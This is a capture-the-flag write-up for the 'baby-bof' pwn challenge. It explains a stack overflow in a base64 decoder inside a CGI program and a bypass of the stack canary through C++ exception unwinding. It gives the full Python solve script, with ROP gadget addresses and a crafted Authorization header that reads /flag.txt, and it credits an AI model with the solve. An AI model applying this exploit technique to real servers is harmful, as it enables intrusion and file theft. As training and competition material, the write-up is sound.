---
title: "baby-bof — pwn"
date: "2026-05-31"
---

# baby-bof · pwn · 804 pts

**Flag:** `grey{5tuck_th3_l4nd1ng_w1th_3xc3pt10n4l_p3rf0rm4nc3_3b6ab6b4}`

## Challenge

> We identified a stack buffer overflow in the `index.cgi` program. Can you exploit it?
> The flag is in `/flag.txt` on the server.

Presented as `nc challs.nusgreyhats.org 32367`, but the service is actually an **HTTP/CGI**
app: `lighttpd` (`:8080` in-container -> host `:32367`) runs the CGI on every request. The
CGI reads HTTP Basic credentials from the `Authorization` header, so the whole attack is
driven by a single header value.

`handout/` contained `index.cpp` (the CGI source), `Dockerfile`, `lighttpd.conf`,
`docker-compose.yml`, and a dummy `flag.txt`.

## Recon

**Build flags** (from the `Dockerfile`):

```sh
g++ -std=c++17 -static -o /var/www/html/index.cgi -fstack-protector-strong -no-pie index.cpp
```

So `index.cgi` is a **static, non-PIE x86-64 ELF with a stack canary and NX**. Two
consequences matter:

- **Static + non-PIE** -> all code and the entire statically-linked glibc live at fixed
  addresses. No leak is needed, and there is an enormous supply of ROP gadgets and direct
  syscall wrappers (`open`/`read`/`write`).
- **Stack canary + per-request `fork`+`exec`** -> the canary is freshly randomized for every
  request and there is **no info-leak path back to the client**, so the canary cannot be
  brute-forced byte-by-byte or leaked. A naïve "smash the return address" overflow dies at
  the canary check.

**Program flow** (`main`): read `/flag.txt` into a local `flag[0x20]`, print the CGI header,
then call `validate_auth(authorization, flag)` **inside a `try { } catch (const
std::invalid_argument&)`**.

## Vulnerability / key insight

### The bug — unbounded base64 decode into a fixed stack buffer

`validate_auth` decodes the Basic-auth blob into a fixed 256-byte stack buffer:

```cpp
bool validate_auth(char *authorization, const char *flag) {
    char decoded[0x100];
    ...
    basic_auth = authorization + 6;       // skip "Basic "
    decode_base64(basic_auth, decoded);   // <-- no output-length bound
    ...
}
```

`decode_base64` writes `output[output_index++] = ...` for every decoded byte with **no
check against the size of `decoded`**. A long enough `Authorization: Basic <b64>` header
overflows `decoded[0x100]` straight up the stack — over the saved canary, saved RBP, and
saved return address.

Frame layout (from disassembling `validate_auth`): `decoded` starts at `rbp-0x110`, the
canary is at `rbp-0x8` (offset `0x108` into `decoded`), saved RBP at offset `0x110`, and the
saved return address at offset `0x118`.

### The twist — bypass the canary with C++ exception unwinding

The return address is writable, but a *normal* return from `validate_auth` runs the canary
check (`__stack_chk_fail`) and aborts, and the canary is unknown. The unlock is the
`try/catch` in `main`:

**Throw a C++ exception *after* the overflow has been written.** `decode_base64` rejects an
invalid base64 character (`base64_value` -> `throw std::invalid_argument`). So the payload is
`base64(overflow_bytes)` followed by an invalid-base64 suffix (`!!!!`): the valid prefix
decodes and **performs the entire overflow first**, then the `!` characters trigger the
throw.

When the exception propagates, the C++ unwinder walks the stack to find `main`'s handler —
and to unwind `validate_auth`'s frame it consumes the **saved return-address slot we just
overwrote**. That path never executes the function's canary-checking epilogue. By placing a
crafted "throw site" address in the saved-RA slot and a faked landing context above it, the
unwinder is steered into attacker-controlled state and ultimately **returns off the extended
overflow into a ROP chain** — all without ever validating the canary.

This is the whole challenge: *the fresh-per-request canary gates the normal return, but the
exception-unwind path is canary-blind and consumes the same attacker-controlled slots.*

## Exploitation

The binary is static/non-PIE, so the ROP uses fixed gadget and libc-wrapper addresses
resolved directly from `index.cgi`:

```
POP_RDI               = 0x403265   # pop rdi ; ret
POP_RSI               = 0x405f45   # pop rsi ; ret
POP_RDX_RBX           = 0x484767   # pop rdx ; pop rbx ; ret
POP_RAX_RDX_RBX       = 0x484766   # pop rax ; pop rdx ; pop rbx ; ret
MOV_QWORD_RBX_RAX_POP = 0x48ca68   # mov [rbx], rax ; pop rax ; pop rdx ; pop rbx ; ret
OPEN  = 0x4556f0   READ = 0x455820   WRITE = 0x4558c0     # static glibc syscall wrappers
HEADER         = 0x48f0fb   # "Content-Type: text/plain\n"  (25 bytes)
HEADER_NEWLINE = 0x48f113   # "\n"
BSS = 0x4caa00 (scratch for the path string)   BUF = 0x4cab00 (read buffer)
FAKE_THROW_SITE = 0x40a42e  # the saved-RA value that drives the unwinder into our frame
```

### Step 1 — lay out the overflow

Build `A*0x158 + rop`, then patch the canary/RBP/RA region:

- offset `0x108` (canary slot): junk — irrelevant, because we never take the canary-checked
  normal return.
- offset `0x110` (saved RBP): junk.
- offset `0x118` (saved RA): `FAKE_THROW_SITE`.
- `0x120 ... 0x158`: padding for the landing-pad gap, after which the **ROP chain** begins.

### Step 2 — the ROP chain

The header that `main` printed via buffered stdio (`print_plain_header`) is lost once
control is hijacked, so the chain first re-emits a valid CGI header directly with the
`write` syscall, then reads the flag:

```
write(1, HEADER, 25)            # "Content-Type: text/plain\n"
write(1, HEADER_NEWLINE, 1)     # "\n"   -> completes the CGI header block

# write the string "/flag.txt\0" into static scratch memory (BSS)
[POP_RAX_RDX_RBX] rax="/flag.tx", rbx=BSS ; mov [BSS], rax
[MOV_QWORD...]    rax="t\0\0\0\0\0\0\0", rbx=BSS+8 ; mov [BSS+8], rax

open(BSS, 0, 0)                 # open("/flag.txt", O_RDONLY)  -> fd
read(3, BUF, 0x80)              # read the flag into BUF
write(1, BUF, 0x80)             # send it to the client
```

`open` is expected to return file descriptor `3` — the next free fd in a clean CGI process,
with stdin/stdout/stderr occupying 0/1/2.

### Step 3 — fire it over HTTP

Send a single request whose `Authorization` header carries `Basic <base64(payload)>!!!!`.
The valid base64 decodes and overflows; the `!!!!` throws; the unwinder lands in the faked
frame and runs the ROP chain; the response body is the contents of `/flag.txt`.

```
$ python solve.py challs.nusgreyhats.org 32367
grey{5tuck_th3_l4nd1ng_w1th_3xc3pt10n4l_p3rf0rm4nc3_3b6ab6b4}
```

### Full exploit

`solve/solve.py` (run as `python solve.py <host> <port>`):

```python
#!/usr/bin/env python3
import base64, re, socket, struct, sys

def p64(value):
    return struct.pack("<Q", value)

POP_RDI = 0x403265
POP_RSI = 0x405F45
POP_RDX_RBX = 0x484767
POP_RAX_RDX_RBX = 0x484766
MOV_QWORD_RBX_RAX_POP = 0x48CA68
OPEN = 0x4556F0
READ = 0x455820
WRITE = 0x4558C0
FAKE_THROW_SITE = 0x40A42E
HEADER = 0x48F0FB
HEADER_NEWLINE = 0x48F113
BSS = 0x4CAA00
BUF = 0x4CAB00

def build_payload():
    chain = []
    # The normal stdio header is buffered and lost when control is hijacked,
    # so emit a valid CGI header with write(1, ...).
    chain += [POP_RDI, 1, POP_RSI, HEADER, POP_RDX_RBX, 25, 0, WRITE]
    chain += [POP_RDI, 1, POP_RSI, HEADER_NEWLINE, POP_RDX_RBX, 1, 0, WRITE]
    # Write "/flag.txt" into writable static storage.
    chain += [POP_RAX_RDX_RBX, int.from_bytes(b"/flag.tx", "little"), 0, BSS]
    chain += [MOV_QWORD_RBX_RAX_POP, int.from_bytes(b"t\0\0\0\0\0\0\0", "little"), 0, BSS + 8]
    chain += [MOV_QWORD_RBX_RAX_POP, 0, 0, 0]
    chain += [POP_RDI, BSS, POP_RSI, 0, POP_RDX_RBX, 0, 0, OPEN]
    chain += [POP_RDI, 3, POP_RSI, BUF, POP_RDX_RBX, 0x80, 0, READ]
    chain += [POP_RDI, 1, POP_RSI, BUF, POP_RDX_RBX, 0x80, 0, WRITE]

    rop = b"".join(p64(x) for x in chain)
    data = bytearray(b"A" * 0x158 + rop)
    data[0x108:0x110] = b"C" * 8            # canary slot (irrelevant on the unwind path)
    data[0x110:0x118] = b"B" * 8            # saved RBP
    data[0x118:0x120] = p64(FAKE_THROW_SITE)  # saved RA -> drives the unwinder
    while len(data) % 3:
        data += b"P"
    return "Basic " + base64.b64encode(data).decode() + "!!!!"  # invalid suffix => throw

def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "challs.nusgreyhats.org"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 32367
    payload = build_payload()
    request = (
        f"GET /index.cgi HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        f"Authorization: {payload}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    with socket.create_connection((host, port), timeout=10) as sock:
        sock.sendall(request)
        response = b""
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response += chunk
    body = response.split(b"\r\n\r\n", 1)[-1].rstrip(b"\0")
    match = re.search(rb"grey\{[^}]+\}", body)
    print(match.group(0).decode() if match else body.decode("latin1", "replace"))

if __name__ == "__main__":
    main()
```

## TL;DR

`decode_base64()` writes unbounded decoded Basic-Auth data into a `0x100` stack buffer.
Invalid base64 triggers a C++ exception *after* the overflow, bypassing `validate_auth`'s
fresh-per-request canary via stack unwinding. The exploit fakes an exception landing frame,
pivots into a ROP chain, writes `/flag.txt` into `.bss`, then calls the static binary's
`open`/`read`/`write` wrappers to print the flag.

## Model & time

Solved with **gpt-5.5 thinking**, in roughly **20–25 minutes**.
